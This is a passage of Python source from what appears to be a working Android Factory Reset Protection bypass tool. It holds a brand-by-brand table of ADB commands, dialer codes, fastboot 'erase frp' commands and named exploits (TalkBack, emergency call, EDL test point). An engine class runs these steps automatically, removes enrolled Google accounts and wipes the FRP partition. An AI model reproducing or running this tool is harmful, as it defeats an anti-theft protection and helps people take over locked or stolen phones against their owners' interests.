        ],
        bootloader_unlock=True,
        methods=[
            ExploitMethod("Hidden Menu (3845#*[model]#)", "Dial code 3845#*[model]# to access hidden settings → enable USB debugging", "easy", success_rate="High (LG G/V series)"),
            ExploitMethod("Fastboot FRP Erase", "Unlock bootloader, bootloader erase frp", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("ADB + Provisioning", "With USB debugging, bypass via content provider", "easy", requires_usb_debugging=True, success_rate="High"),
            ExploitMethod("Test Point + EDL (Qualcomm)", "Open device, short test point, EDL mode, bypass via QFIL", "hard", requires_test_point=True, requires_edl=True, success_rate="Very High"),
        ],
        notes=[
            "LG has hidden menu accessed via dialer codes",
            "3845#*[model]# opens hidden settings menu",
            "From hidden menu, navigate to settings → enable USB debugging",
            "LG devices with removable battery: use test point if needed",
            "LG discontinued mobile division but devices still in use"
        ]
    )

    db[Brand.SONY] = BrandConfig(
        name="Sony Xperia",
        brand_id=Brand.SONY,
        aliases=["sony", "xperia"],
        package_patterns=["com.sonymobile.*", "com.sonyericsson.*"],
        dialer_codes=["*#*#7378423#*#*", "*#*#8351#*#*"],
        adb_commands=[
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set provisioned flag"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "pm disable-user --user 0 com.sonymobile.setupwizard 2>/dev/null", "desc": "Disable Xperia setup wizard"},
            {"cmd": "pm uninstall --user 0 com.sonyericsson.localcontacts 2>/dev/null", "desc": "Remove local contacts backup"},
            {"cmd": "settings put secure user_setup_complete 1", "desc": "Alternate setup complete"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot oem unlock 0x[UNLOCK_CODE]",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        brand_account="Sony / Google Account",
        methods=[
            ExploitMethod("Service Menu (*#*#7378423#*#*)", "Access service menu → settings → enable USB debugging", "easy", success_rate="High (Xperia XZ/X1/X5)"),
            ExploitMethod("Fastboot FRP Erase", "With unlocked bootloader, fastboot erase frp", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("ADB + Provisioning Flags", "With USB debugging, set user_setup_complete", "easy", requires_usb_debugging=True, success_rate="High"),
            ExploitMethod("New Phone Setup Bypass", "Skip add account → use browser to enable debugging", "medium", success_rate="Medium"),
        ],
        notes=[
            "Sony service menu: *#*#7378423#*#* (service) / *#*#8351#*#* (voice mail)",
            "From service menu, navigate to Service Settings → Set up",
            "Enable USB debugging from Developer Options if accessible",
            "Sony bootloader unlock available at developer.sony.com",
            "Xperia devices with Android 12+ have additional FRP protections"
        ]
    )

    # ─── Transsion (Tecno/Infinix/Itel) ───────────────────────────────────

    for br, nm, pkgs in [
        (Brand.TECNO, "Tecno", ["com.transsion.*", "com.tecno.*"]),
        (Brand.INFINIX, "Infinix", ["com.transsion.*", "com.infinix.*"]),
        (Brand.ITEL, "Itel", ["com.transsion.*", "com.itel.*"]),
    ]:
        db[br] = BrandConfig(
            name=nm,
            brand_id=br,
            aliases=[nm.lower(), "transsion"],
            package_patterns=pkgs + ["com.google.android.*"],
            dialer_codes=["*#*#83781#*#*", "*#*#3646633#*#*"],
            adb_commands=[
                {"cmd": f"pm uninstall --user 0 com.transsion.account 2>/dev/null", "desc": f"Remove {nm} Account"},
                {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
                {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
                {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
                {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
                {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
                {"cmd": f"pm disable-user --user 0 com.transsion.setupwizard 2>/dev/null", "desc": f"Disable {nm} setup wizard"},
                {"cmd": "pm uninstall --user 0 com.google.android.gsf.login 2>/dev/null", "desc": "Remove GSF login"},
            ],
            fastboot_commands=[
                "fastboot erase frp",
                "fastboot reboot",
            ],
            edl_required=True,
            mtk_required=True,
            brand_account=f"{nm} Account",
            methods=[
                ExploitMethod("MTK EDL + SP Flash Tool", "Use MediaTek EDL mode with SP Flash Tool to write FRP-cleared firmware", "hard", requires_edl=True, success_rate="Very High (all MTK)"),
                ExploitMethod("MTK Client", "Use mtkclient tool to bypass FRP on MediaTek Transsion devices", "medium", requires_edl=True, success_rate="High"),
                ExploitMethod("Engineering Mode", "Dial code to access engineering mode → USB debugging → ADB bypass", "easy", success_rate="Medium (older models)"),
                ExploitMethod("TalkBack Exploit", "Accessibility bypass on HiOS/XOS", "easy", success_rate="Medium"),
            ],
            notes=[
                f"{nm} devices primarily use MediaTek chipsets",
                "MTK EDL mode is the most reliable bypass method",
                "Use mtkclient or SP Flash Tool for EDL flashing",
                "Test point locations vary by model — check forum posts",
                "Some newer models have patched EDL (no auth)"
            ]
        )

    # ─── Nokia ────────────────────────────────────────────────────────────

    db[Brand.NOKIA] = BrandConfig(
        name="Nokia / HMD Global",
        brand_id=Brand.NOKIA,
        aliases=["nokia", "hmd"],
        package_patterns=["com.nokia.*", "com.hmd.*"],
        dialer_codes=["*#*#4636#*#*"],
        adb_commands=[
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "pm disable-user --user 0 com.nokia.setupwizard 2>/dev/null", "desc": "Disable Nokia setup wizard"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot flashing unlock",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        brand_account="Google Account",
        methods=[
            ExploitMethod("Fastboot FRP Erase", "With unlocked bootloader, fastboot erase frp", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("OST LA Tool", "Use Nokia OST LA (offline) tool to flash stock firmware", "hard", success_rate="High"),
            ExploitMethod("ADB + Provisioning", "With USB debugging, set provisioning flags", "easy", requires_usb_debugging=True, success_rate="Medium"),
            ExploitMethod("Emergency Call Exploit", "Emergency call → contacts → settings", "easy", success_rate="Medium (Android 10/11)"),
        ],
        notes=[
            "Nokia uses Android One — near-stock Android",
            "Bootloader unlock requires unlock code from HMD",
            "Some Nokia devices have EDL mode (Qualcomm)",
            "OST LA tool is specific to Nokia devices"
        ]
    )

    db[Brand.ASUS] = BrandConfig(
        name="Asus",
        brand_id=Brand.ASUS,
        aliases=["asus", "zenfone"],
        package_patterns=["com.asus.*"],
        dialer_codes=["*#*#7378423#*#*", "*#*#3424#*#*"],
        adb_commands=[
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "pm disable-user --user 0 com.asus.setupwizard 2>/dev/null", "desc": "Disable Asus setup wizard"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        methods=[
            ExploitMethod("Fastboot FRP Erase", "With unlocked bootloader, fastboot erase frp", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("ADB + Provisioning", "With USB debugging, bypass via content provider", "easy", requires_usb_debugging=True, success_rate="High"),
            ExploitMethod("TalkBack Exploit", "Accessibility bypass on ZenUI", "easy", success_rate="Medium"),
        ],
        notes=[
            "Asus bootloader unlock from asus.com/zentalk",
            "Some Zenfone devices have RAW backup/restore exploit",
            "Dialer codes for testing: *#*#7378423#*#*"
        ]
    )

    # ─── Generic ──────────────────────────────────────────────────────────

    db[Brand.GENERIC] = BrandConfig(
        name="Generic Android",
        brand_id=Brand.GENERIC,
        aliases=["generic", "android", "other"],
        package_patterns=["com.google.android.*"],
        dialer_codes=["*#*#4636#*#*"],
        adb_commands=[
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "settings put secure user_setup_complete 1", "desc": "Alternate setup complete"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        methods=[
            ExploitMethod("ADB Provisioning", "Universal ADB content provider bypass", "easy", requires_usb_debugging=True, success_rate="High"),
            ExploitMethod("Fastboot FRP Erase", "Universal fastboot method", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("TalkBack Exploit", "Universal accessibility bypass", "easy", success_rate="Medium"),
            ExploitMethod("Emergency Call Exploit", "Emergency call → settings access", "easy", success_rate="Medium"),
            ExploitMethod("OTG Mouse Exploit", "Use OTG mouse to navigate setup screens", "easy", success_rate="Low-Medium"),
        ],
        notes=[
            "Generic methods work on most Android devices",
            "Try TalkBack + emergency call combo first",
            "OTG cable can help navigate locked FRP screens",
            "Check XDA Developers for device-specific methods"
        ]
    )

    return db


# ─── Tool Execution Engine ──────────────────────────────────────────────────

class ADBError(Exception):
    """Raised when an ADB command fails."""
    pass

class FastbootError(Exception):
    """Raised when a fastboot command fails."""
    pass


def check_tool(tool: str) -> bool:
    """Check if a required tool is available in PATH."""
    return shutil.which(tool) is not None


def run_command(cmd: str, timeout: int = 30, capture_output: bool = True) -> Tuple[int, str, str]:
    """
    Run a shell command and return (returncode, stdout, stderr).
    Raises subprocess.TimeoutExpired on timeout.
    """
    try:
        result = subprocess.run(
            cmd,
            shell=True,
            capture_output=capture_output,
            text=True,
            timeout=timeout,
        )
        return result.returncode, result.stdout.strip(), result.stderr.strip()
    except subprocess.TimeoutExpired:
        raise
    except Exception as e:
        return -1, "", str(e)


def adb_shell(cmd: str, serial: Optional[str] = None, timeout: int = 15) -> Tuple[int, str, str]:
    """Execute an ADB shell command, optionally targeting a specific device."""
    target = f"-s {serial} " if serial else ""
    return run_command(f"adb {target}shell {cmd}", timeout=timeout)


def adb_getprop(prop: str, serial: Optional[str] = None) -> str:
    """Read a single Android system property via ADB."""
    code, out, _ = adb_shell(f"getprop {prop}", serial=serial, timeout=8)
    return out.strip() if code == 0 else ""


def parse_adb_devices(output: str) -> List[Dict[str, str]]:
    """Parse `adb devices` output into a list of serial/state entries."""
    devices = []
    for line in output.strip().splitlines()[1:]:
        line = line.strip()
        if not line:
            continue
        parts = line.split()
        if len(parts) >= 2:
            devices.append({"serial": parts[0], "state": parts[1]})
    return devices


def parse_fastboot_devices(output: str) -> List[Dict[str, str]]:
    """Parse `fastboot devices` output."""
    devices = []
    for line in output.strip().splitlines():
        line = line.strip()
        if not line:
            continue
        parts = line.split()
        if parts:
            devices.append({"serial": parts[0], "state": parts[1] if len(parts) > 1 else "fastboot"})
    return devices


def fetch_adb_device_info(serial: Optional[str] = None) -> Dict[str, Any]:
    """Collect detailed device information over ADB."""
    target = f"-s {serial} " if serial else ""
    code, serial_out, _ = run_command(f"adb {target}get-serialno", timeout=8)
    device_serial = serial_out.strip() if code == 0 else (serial or "")

    props = {
        "manufacturer": "ro.product.manufacturer",
        "product_brand": "ro.product.brand",
        "model": "ro.product.model",
        "device_codename": "ro.product.device",
        "product_name": "ro.product.name",
        "android_version": "ro.build.version.release",
        "android_sdk": "ro.build.version.sdk",
        "security_patch": "ro.build.version.security_patch",
        "build_fingerprint": "ro.build.fingerprint",
        "build_id": "ro.build.display.id",
        "hardware": "ro.hardware",
        "platform": "ro.board.platform",
        "baseband": "gsm.version.baseband",
        "usb_state": "sys.usb.state",
        "boot_completed": "sys.boot_completed",
        "verified_boot_state": "ro.boot.verifiedbootstate",
    }

    info: Dict[str, Any] = {"serial": device_serial, "mode": "adb"}
    for key, prop in props.items():
        info[key] = adb_getprop(prop, serial)

    # Backward-compatible alias
    info["device_model"] = info.get("model", "")

    frp_raw = adb_getprop("ro.boot.frpLock", serial)
    if frp_raw:
        info["frp_locked"] = frp_raw.lower() in ("true", "1", "yes")
    else:
        info["frp_locked"] = None

    locked_raw = adb_getprop("ro.boot.flash.locked", serial)
    if locked_raw:
        info["bootloader_locked"] = locked_raw == "1"
    else:
        unlock_raw = adb_getprop("ro.boot.verifiedbootstate", serial)
        if unlock_raw:
            info["bootloader_locked"] = unlock_raw.lower() not in ("orange", "unlocked")
        else:
            info["bootloader_locked"] = None

    code, batt_out, _ = adb_shell("dumpsys battery | grep level", serial=serial, timeout=8)
    if code == 0 and "level:" in batt_out:
        try:
            info["battery_level"] = int(batt_out.split("level:")[-1].strip().split()[0])
        except (ValueError, IndexError):
            info["battery_level"] = None
    else:
        info["battery_level"] = None

    return info


def fetch_fastboot_device_info(serial: str) -> Dict[str, Any]:
    """Collect device information in fastboot mode."""
    info: Dict[str, Any] = {"serial": serial, "mode": "fastboot"}

    for var, key in [
        ("product", "fastboot_product"),
        ("serialno", "serial"),
        ("unlocked", "fastboot_unlocked"),
        ("secure", "fastboot_secure"),
        ("version-baseband", "baseband"),
        ("version-bootloader", "bootloader_version"),
        ("current-slot", "slot"),
    ]:
        code, out, err = run_command(f"fastboot -s {serial} getvar {var}", timeout=8)
        combined = f"{out}\n{err}"
        match = re.search(rf"{var}:\s*(.+)", combined, re.IGNORECASE)
        if match:
            value = match.group(1).strip()
            info[key] = value
            if var == "product":
                info["device_model"] = value
                info["model"] = value
            if var == "unlocked":
                info["bootloader_locked"] = value.lower() not in ("yes", "true", "1")

    return info


def detect_chipset(state: Dict[str, Any]) -> Dict[str, Any]:
    """Classify chipset vendor from hardware/platform properties."""
    text = " ".join([
        state.get("platform", ""),
        state.get("hardware", ""),
        state.get("baseband", ""),
        state.get("build_fingerprint", ""),
        state.get("device_model", ""),
    ]).lower()

    for patterns, vendor, is_mtk, is_qcom in CHIPSET_RULES:
        if any(p in text for p in patterns):
            soc = state.get("platform") or state.get("hardware") or "Unknown"
            return {
                "vendor": vendor,
                "soc": soc,
                "is_mtk": is_mtk,
                "is_qualcomm": is_qcom,
                "is_exynos": "exynos" in vendor.lower(),
            }

    soc = state.get("platform") or state.get("hardware") or "Unknown"
    return {
        "vendor": "Unknown",
        "soc": soc,
        "is_mtk": False,
        "is_qualcomm": False,
        "is_exynos": False,
    }


def fetch_google_accounts(serial: Optional[str] = None) -> List[str]:
    """Detect enrolled Google accounts via dumpsys account."""
    accounts: List[str] = []
    code, out, _ = adb_shell("dumpsys account", serial=serial, timeout=12)
    if code != 0 or not out.strip():
        return accounts

    for line in out.splitlines():
        lower = line.lower()
        if "com.google" not in lower:
            continue
        match = re.search(r"name=([^,\}\]]+)", line)
        if match:
            name = match.group(1).strip()
            if name and name not in accounts:
                accounts.append(name)

    return accounts


def detect_frp_type(state: Dict[str, Any], google_accounts: List[str]) -> str:
    """Classify whether FRP is Google-account or brand-account based."""
    if google_accounts:
        return "google"
    brand = (state.get("product_brand") or state.get("manufacturer") or "").lower()
    if any(x in brand for x in ("xiaomi", "redmi", "poco", "huawei", "honor", "vivo", "oppo", "realme", "samsung")):
        return "brand"
    if state.get("frp_locked") is True:
        return "unknown"
    return "none"


def detect_brand_from_fastboot(state: Dict[str, Any]) -> Optional[Brand]:
    """Guess brand from fastboot product name."""
    product = (state.get("fastboot_product") or state.get("device_model") or "").lower()
    if not product:
        return None
    for brand, config in build_brand_database().items():
        for alias in config.aliases:
            if alias in product:
                return brand
    return None


def recommend_bypass_method(state: Dict[str, Any]) -> Dict[str, Any]:
    """Recommend the best bypass approach for the current device state."""
    if not state.get("connected"):
        return {"action": "connect", "label": "Connect device via USB", "reason": "No device detected"}

    if state.get("connection_mode") == "adb_unauthorized":
        return {"action": "authorize", "label": "Authorize USB debugging", "reason": "ADB unauthorized"}

    if state.get("fastboot_device"):
        if state.get("bootloader_locked") is True:
            return {"action": "manual", "label": "Unlock bootloader first", "reason": "Bootloader locked in fastboot"}
        return {"action": "partition_wipe", "label": "Partition FRP wipe (fastboot)", "reason": "Device in fastboot with unlocked bootloader"}

    if state.get("adb_authorized"):
        if state.get("google_account_present"):
            return {"action": "google_remove", "label": "Remove Google account + ADB bypass", "reason": "Google account detected on device"}
        if state.get("frp_locked") is False:
            return {"action": "none", "label": "FRP appears clear", "reason": "ro.boot.frpLock reports unlocked"}
        if state.get("bootloader_locked") is False:
            return {"action": "auto", "label": "Auto bypass (ADB then fastboot)", "reason": "ADB authorized, bootloader unlocked"}
        return {"action": "adb", "label": "ADB bypass", "reason": "USB debugging authorized"}

    return {"action": "manual", "label": "Manual methods", "reason": "Insufficient access for automated bypass"}


def enrich_device_state(state: Dict[str, Any]) -> Dict[str, Any]:
    """Add chipset, Google account, and recommendation metadata to device state."""
    chipset = detect_chipset(state)
    state["chipset_vendor"] = chipset["vendor"]
    state["chipset_soc"] = chipset["soc"]
    state["chipset_is_mtk"] = chipset["is_mtk"]
    state["chipset_is_qualcomm"] = chipset["is_qualcomm"]
    state["chipset_is_exynos"] = chipset["is_exynos"]

    if state.get("adb_authorized") and state.get("serial"):
        accounts = fetch_google_accounts(state["serial"])
        state["google_accounts"] = accounts
        state["google_account_present"] = len(accounts) > 0
    else:
        state["google_accounts"] = []
        state["google_account_present"] = False

    state["frp_type"] = detect_frp_type(state, state["google_accounts"])
    state["recommended_method"] = recommend_bypass_method(state)
    return state


def check_device_state() -> Dict[str, Any]:
    """Detect connected devices and collect full device information."""
    state: Dict[str, Any] = {
        "connected": False,
        "connection_mode": "none",
        "adb_device": False,
        "fastboot_device": False,
        "adb_authorized": False,
        "adb_status": "none",
        "device_count": 0,
        "devices": [],
        "serial": "",
        "manufacturer": "",
        "product_brand": "",
        "device_model": "",
        "model": "",
        "device_codename": "",
        "product_name": "",
        "android_version": "",
        "android_sdk": "",
        "security_patch": "",
        "build_fingerprint": "",
        "build_id": "",
        "hardware": "",
        "platform": "",
        "baseband": "",
        "battery_level": None,
        "usb_state": "",
        "boot_completed": "",
        "verified_boot_state": "",
        "bootloader_locked": None,
        "frp_locked": None,
        "fastboot_product": "",
        "fastboot_unlocked": "",
        "fastboot_secure": "",
        "bootloader_version": "",
        "slot": "",
        "chipset_vendor": "",
        "chipset_soc": "",
        "chipset_is_mtk": False,
        "chipset_is_qualcomm": False,
        "chipset_is_exynos": False,
        "google_accounts": [],
        "google_account_present": False,
        "frp_type": "none",
        "recommended_method": {},
        "last_updated": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    }

    adb_entries: List[Dict[str, str]] = []
    code, out, _ = run_command("adb devices", timeout=5)
    if code == 0:
        adb_entries = parse_adb_devices(out)

    fastboot_entries: List[Dict[str, str]] = []
    code, out, _ = run_command("fastboot devices", timeout=5)
    if code == 0:
        fastboot_entries = parse_fastboot_devices(out)

    state["device_count"] = len(adb_entries) + len(fastboot_entries)
    state["devices"] = [
        {**entry, "mode": "adb"} for entry in adb_entries
    ] + [
        {**entry, "mode": "fastboot"} for entry in fastboot_entries
    ]

    authorized = [d for d in adb_entries if d["state"] == "device"]
    unauthorized = [d for d in adb_entries if d["state"] == "unauthorized"]

    if authorized:
        primary = authorized[0]
        state["connected"] = True
        state["connection_mode"] = "adb"
        state["adb_device"] = True
        state["adb_authorized"] = True
        state["adb_status"] = "device"
        info = fetch_adb_device_info(primary["serial"])
        for k, v in info.items():
            if (v is not None and v != "") or k in ("frp_locked", "bootloader_locked", "battery_level"):
                state[k] = v
    elif unauthorized:
        primary = unauthorized[0]
        state["connected"] = True
        state["connection_mode"] = "adb_unauthorized"
        state["adb_device"] = True
        state["adb_authorized"] = False
        state["adb_status"] = "unauthorized"
        state["serial"] = primary["serial"]
    elif fastboot_entries:
        primary = fastboot_entries[0]
        state["connected"] = True
        state["connection_mode"] = "fastboot"
        state["fastboot_device"] = True
        state["adb_status"] = "none"
        info = fetch_fastboot_device_info(primary["serial"])
        for k, v in info.items():
            if (v is not None and v != "") or k in ("bootloader_locked",):
                state[k] = v
    elif adb_entries:
        primary = adb_entries[0]
        state["connected"] = True
        state["connection_mode"] = "adb_offline"
        state["adb_device"] = True
        state["adb_status"] = primary["state"]
        state["serial"] = primary["serial"]

    return enrich_device_state(state)


def adb_command(cmd: str, timeout: int = 15) -> Tuple[int, str, str]:
    """Execute an ADB shell command on the default/only connected device."""
    return adb_shell(cmd, timeout=timeout)


def adb_tcp(ip: str, port: int = 5555) -> bool:
    """Connect to ADB over TCP/IP."""
    code, out, err = run_command(f"adb connect {ip}:{port}", timeout=10)
    return "connected" in out.lower() or "already connected" in out.lower()


def fastboot_command(cmd: str, serial: Optional[str] = None, timeout: int = 15) -> Tuple[int, str, str]:
    """Execute a fastboot command, optionally targeting a specific device."""
    if serial and cmd.startswith("fastboot ") and "-s " not in cmd:
        cmd = f"fastboot -s {serial} {cmd[9:]}"
    return run_command(cmd, timeout=timeout)


# ─── FRP Bypass Methods ─────────────────────────────────────────────────────

class BypassEngine:
    """Core engine to execute FRP bypass methods."""

    def __init__(self, brand_config: BrandConfig, device_state: Dict[str, Any]):
        self.config = brand_config
        self.state = device_state
        self.results: List[Dict[str, Any]] = []

    def detect_brand_from_device(self) -> Optional[Brand]:
        """Auto-detect device brand from ADB or fastboot properties."""
        if self.state.get("adb_authorized"):
            fp = self.state.get("build_fingerprint", "").lower()
            model = self.state.get("device_model", "").lower()
            manufacturer = self.state.get("manufacturer", "").lower()
            product_brand = self.state.get("product_brand", "").lower()
            search_text = " ".join([fp, model, manufacturer, product_brand])

            for brand, config in build_brand_database().items():
                for alias in config.aliases:
                    if alias in search_text:
                        return brand

        fastboot_brand = detect_brand_from_fastboot(self.state)
        if fastboot_brand:
            return fastboot_brand
        return None

    def _serial(self) -> Optional[str]:
        return self.state.get("serial") or None

    def _run_adb_steps(self, commands: List[Dict[str, str]], silent: bool = False) -> bool:
        """Execute a list of ADB command steps."""
        if not self.state.get("adb_authorized"):
            return False

        success = False
        serial = self._serial()
        for cmd_info in commands:
            cmd = cmd_info["cmd"]
            desc = cmd_info.get("desc", cmd)
            if not silent and RICH_AVAILABLE:
                console.print(f"  [dim]→ {desc}...[/dim]")

            code, out, err = adb_shell(cmd, serial=serial)
            if code == 0:
                success = True
                if not silent and RICH_AVAILABLE:
                    console.print(f"  [green]✓ {desc} — OK[/green]")
            elif not silent and RICH_AVAILABLE:
                console.print(f"  [yellow]⚠ {desc} — skipped[/yellow]")

            self.results.append({
                "command": cmd,
                "description": desc,
                "success": code == 0,
                "output": out,
                "error": err,
            })
            time.sleep(0.3)
        return success

    def run_google_account_removal(self, silent: bool = False) -> bool:
        """Detect and remove Google accounts / clear GSF binding."""
        if not self.state.get("adb_authorized"):
            if not silent and RICH_AVAILABLE:
                console.print("[red]ADB not authorized. Cannot remove Google account.[/red]")
            return False

        if not silent and RICH_AVAILABLE:
            accounts = self.state.get("google_accounts") or []
            if accounts:
                console.print(f"\n[cyan]▶ Removing Google account(s): {', '.join(accounts)}[/cyan]")
            else:
                console.print("\n[cyan]▶ Clearing Google FRP binding (GSF/GMS)...[/cyan]")

        serial = self._serial()
        for account in self.state.get("google_accounts") or []:
            safe = account.replace("'", "")
            cmd = f"cmd account remove com.google {safe} 2>/dev/null || pm remove-user 0 2>/dev/null"
            code, out, err = adb_shell(cmd, serial=serial)
            self.results.append({
                "command": cmd,
                "description": f"Remove Google account: {account}",
                "success": code == 0,
                "output": out,
                "error": err,
            })

        return self._run_adb_steps(GOOGLE_REMOVAL_COMMANDS, silent=silent)

    def run_partition_wipe(self, silent: bool = False) -> bool:
        """Erase FRP-related partitions at the fastboot level."""
        serial = self._serial()

        if self.state.get("bootloader_locked") is True:
            msg = "Bootloader is locked — partition wipe requires an unlocked bootloader."
            if not silent and RICH_AVAILABLE:
                console.print(f"[red]{msg}[/red]")
            self.results.append({"command": "precheck", "description": msg, "success": False, "output": ""})
            return False

        if not self.state.get("fastboot_device"):
            if not silent and RICH_AVAILABLE:
                console.print("[yellow]Rebooting to bootloader for partition wipe...[/yellow]")
            target = f"-s {serial} " if serial else ""
            run_command(f"adb {target}reboot bootloader", timeout=10)
            time.sleep(6)
            code, out, _ = run_command("fastboot devices", timeout=5)
            if not out.strip():
                if not silent and RICH_AVAILABLE:
                    console.print("[red]Failed to enter fastboot mode.[/red]")
                return False
            self.state["fastboot_device"] = True

        erase_cmds = [
            c for c in self.config.fastboot_commands
            if "erase" in c.lower() or "format" in c.lower()
        ]
        if not erase_cmds:
            erase_cmds = ["fastboot erase frp"]

        if not silent and RICH_AVAILABLE:
            console.print(f"\n[cyan]▶ Partition-level FRP wipe for {self.config.name}...[/cyan]")

        success = False
        for cmd in erase_cmds:
            if not silent and RICH_AVAILABLE:
                console.print(f"  [dim]→ {cmd}...[/dim]")
            code, out, err = fastboot_command(cmd, serial=serial)
            if code == 0:
                success = True
                if not silent and RICH_AVAILABLE:
                    console.print(f"  [green]✓ {cmd} — OK[/green]")
            elif not silent and RICH_AVAILABLE:
                console.print(f"  [red]✗ {cmd} — Failed: {err}[/red]")
            self.results.append({
                "command": cmd,
                "description": f"Partition wipe: {cmd}",
                "success": code == 0,
                "output": out,
                "error": err,
            })

        fastboot_command("fastboot reboot", serial=serial)
        if not silent and RICH_AVAILABLE:
            console.print("[cyan]↻ Rebooting device after partition wipe...[/cyan]")
        return success

    def run_auto_bypass(self, silent: bool = False) -> Dict[str, Any]:
        """One-click auto mode: pick the best bypass path for the current device."""
        steps_taken: List[str] = []
        overall_success = False

        if not silent and RICH_AVAILABLE:
            console.print(f"\n[bold cyan]▶ Auto Bypass Mode — {self.config.name}[/bold cyan]")

        recommendation = recommend_bypass_method(self.state)
        if recommendation.get("action") == "connect":
            return {"success": False, "steps_taken": steps_taken, "message": recommendation["reason"], "next_step": "connect"}
        if recommendation.get("action") == "authorize":
            return {"success": False, "steps_taken": steps_taken, "message": recommendation["reason"], "next_step": "authorize"}

        if self.state.get("adb_authorized"):
            if self.state.get("google_account_present"):
                if self.run_google_account_removal(silent=silent):
                    steps_taken.append("google_account_removal")
                    overall_success = True

            if self.run_adb_bypass(silent=silent):
                steps_taken.append("adb_bypass")
                overall_success = True

            self.state = check_device_state()
            if self.state.get("frp_locked") is False:
                return {
                    "success": True,
                    "steps_taken": steps_taken,
                    "message": "FRP cleared via ADB auto bypass.",
                    "frp_cleared": True,
                }

        if self.state.get("fastboot_device") or self.state.get("bootloader_locked") is False:
            if self.run_partition_wipe(silent=silent):
                steps_taken.append("partition_wipe")
                overall_success = True
                return {
                    "success": True,
                    "steps_taken": steps_taken,
                    "message": "Partition-level FRP wipe completed.",
                    "frp_cleared": None,
                }

        if not steps_taken:
            return {
                "success": False,
                "steps_taken": steps_taken,
                "message": "Auto bypass could not proceed — try manual methods.",
                "next_step": "manual",
                "recommended_method": recommendation,
            }

        return {
            "success": overall_success,
            "steps_taken": steps_taken,
            "message": "Auto bypass finished — verify FRP status on device.",
            "frp_cleared": None,
        }

    def run_adb_bypass(self, silent: bool = False) -> bool:
        """Execute all ADB-based bypass commands for the brand."""
        if not self.state["adb_authorized"]:
            if not silent and RICH_AVAILABLE:
                console.print("[red]ADB not authorized. Cannot run ADB-based bypass.[/red]")
            return False

        if not silent and RICH_AVAILABLE:
            console.print(f"\n[cyan]▶ Running ADB bypass for {self.config.name}...[/cyan]")

        success = False
        for cmd_info in self.config.adb_commands:
            cmd = cmd_info["cmd"]
            desc = cmd_info.get("desc", cmd)

            if not silent and RICH_AVAILABLE:
                console.print(f"  [dim]→ {desc}...[/dim]")

            code, out, err = adb_command(cmd)

            if code == 0:
                if not silent and RICH_AVAILABLE:
                    console.print(f"  [green]✓ {desc} — OK[/green]")
                success = True
            else:
                if not silent and RICH_AVAILABLE:
                    console.print(f"  [yellow]⚠ {desc} — skipped (not applicable)[/yellow]")

            self.results.append({
                "command": cmd,
                "description": desc,
                "success": code == 0,
                "output": out,
            })
            time.sleep(0.3)

        return success

    def run_fastboot_bypass(self, silent: bool = False) -> bool:
        """Execute all fastboot-based bypass commands."""
        if not self.state["fastboot_device"]:
            if not silent and RICH_AVAILABLE:
                console.print("[yellow]Device not in fastboot mode. Rebooting to bootloader...[/yellow]")
            code, out, err = run_command("adb reboot bootloader", timeout=10)
            time.sleep(5)
            code, out, err = run_command("fastboot devices", timeout=5)
            if not out.strip():
                if not silent and RICH_AVAILABLE:
                    console.print("[red]Failed to enter fastboot mode.[/red]")
                return False

        if not silent and RICH_AVAILABLE:
